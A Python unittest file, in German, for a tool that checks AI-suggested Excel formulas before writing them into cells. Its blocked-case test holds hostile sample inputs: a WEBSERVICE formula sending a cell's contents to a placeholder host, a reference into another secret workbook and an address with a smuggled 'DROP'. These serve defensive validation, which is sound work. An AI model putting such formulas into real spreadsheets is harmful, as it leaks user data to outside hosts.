"""Tests ohne Excel und ohne echte KI:  python -m unittest discover -s tests"""

import json
import os
import sys
import unittest

STICK = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(STICK, "app"))

from aufgaben import analyse_prompt, antwort_lesen, blatt_als_text, kandidaten  # noqa: E402
from excel_quelle import DemoQuelle, spalten_buchstabe, spalten_nummer  # noqa: E402


def ki_antwort(*aufgaben):
    return json.dumps({"aufgaben": list(aufgaben)})


def aufgabe(**k):
    basis = {"frage": "Summe bilden", "fundstelle": "A7", "aktion": "formel",
             "ziel_zellen": ["D8"], "inhalt_en": ["=SUM(D2:D4)"],
             "formel_de": "=SUMME(D2:D4)", "erklaerung": "D8 anklicken …"}
    basis.update(k)
    return basis


class Spalten(unittest.TestCase):
    def test_hin_und_zurueck(self):
        for n in (1, 26, 27, 52, 702, 703, 16384):
            self.assertEqual(spalten_nummer(spalten_buchstabe(n)), n)
        self.assertEqual(spalten_buchstabe(28), "AB")


class Erkennen(unittest.TestCase):
    def test_eingebautes_beispiel(self):
        k = dict(kandidaten(DemoQuelle().lesen()))
        self.assertIn("A6", k)
        self.assertIn("A7", k)
        self.assertNotIn("A1", k)  # Überschrift "Artikel" ist keine Aufgabe

    def test_beispiel_xlsx_mit_notiz(self):
        s = DemoQuelle(os.path.join(STICK, "beispiel.xlsx")).lesen()
        k = dict(kandidaten(s))
        self.assertEqual({"F2", "F3", "F4", "F5", "F6", "D1"}, set(k))
        self.assertTrue(k["D1"].startswith("Notiz:"))

    def test_blatt_text_zeilenweise(self):
        t = blatt_als_text(DemoQuelle().lesen())
        self.assertIn("A1: 'Artikel' | B1: 'Menge'", t)
        self.assertIn("BLATTINHALT", analyse_prompt(DemoQuelle().lesen()))


class AntwortPruefen(unittest.TestCase):
    def test_gueltige_formel(self):
        a = antwort_lesen(ki_antwort(aufgabe()), "Tabelle1")[0]
        self.assertIsNone(a["sperrgrund"])
        self.assertEqual(a["blatt"], "Tabelle1")

    def test_json_mit_text_drumherum(self):
        roh = "Hier ist das Ergebnis:\n```json\n" + ki_antwort(aufgabe()) + "\n```\nViel Erfolg!"
        self.assertEqual(len(antwort_lesen(roh, "T")), 1)

    def test_gesperrte_faelle(self):
        faelle = {
            "gesperrte Funktion": aufgabe(inhalt_en=['=WEBSERVICE("http://x.y/?"&A1)']),
            "andere Datei": aufgabe(inhalt_en=["=[geheim.xlsx]Blatt1!A1"]),
            "ungültige Zelladresse": aufgabe(ziel_zellen=["D8; DROP"]),
            "passt nicht": aufgabe(ziel_zellen=["D2", "D3"], inhalt_en=["=B2*C2"]),
            "beginnt nicht mit =": aufgabe(inhalt_en=["SUM(D2:D4)"]),
            "nur Erklärung": aufgabe(aktion="nur_erklaerung", ziel_zellen=[], inhalt_en=[]),
        }
        for erwartet, a in faelle.items():
            grund = antwort_lesen(ki_antwort(a), "T")[0]["sperrgrund"]
            self.assertIsNotNone(grund, erwartet)
            self.assertIn(erwartet.split()[0].lower(), grund.lower(), erwartet)

    def test_dollarzeichen_in_adresse(self):
        a = antwort_lesen(ki_antwort(aufgabe(ziel_zellen=["$D$8"])), "T")[0]
        self.assertEqual(a["ziel_zellen"], ["D8"])
        self.assertIsNone(a["sperrgrund"])

    def test_unbekannte_aktion_wird_erklaerung(self):
        a = antwort_lesen(ki_antwort(aufgabe(aktion="makro")), "T")[0]
        self.assertEqual(a["aktion"], "nur_erklaerung")
        self.assertIsNotNone(a["sperrgrund"])


class SchreibenUndRueckgaengig(unittest.TestCase):
    def test_demo(self):
        q = DemoQuelle()
        q.schreiben("Tabelle1", "D8", "=SUM(D2:D4)")
        q.schreiben("Tabelle1", "A1", "neu")
        self.assertEqual(q.zellinhalt("Tabelle1", "D8"), "=SUM(D2:D4)")
        q.rueckgaengig()
        self.assertEqual(q.zellinhalt("Tabelle1", "A1"), "Artikel")
        q.rueckgaengig()
        self.assertEqual(q.zellinhalt("Tabelle1", "D8"), "")
        self.assertIsNone(q.rueckgaengig())


if __name__ == "__main__":
    unittest.main()
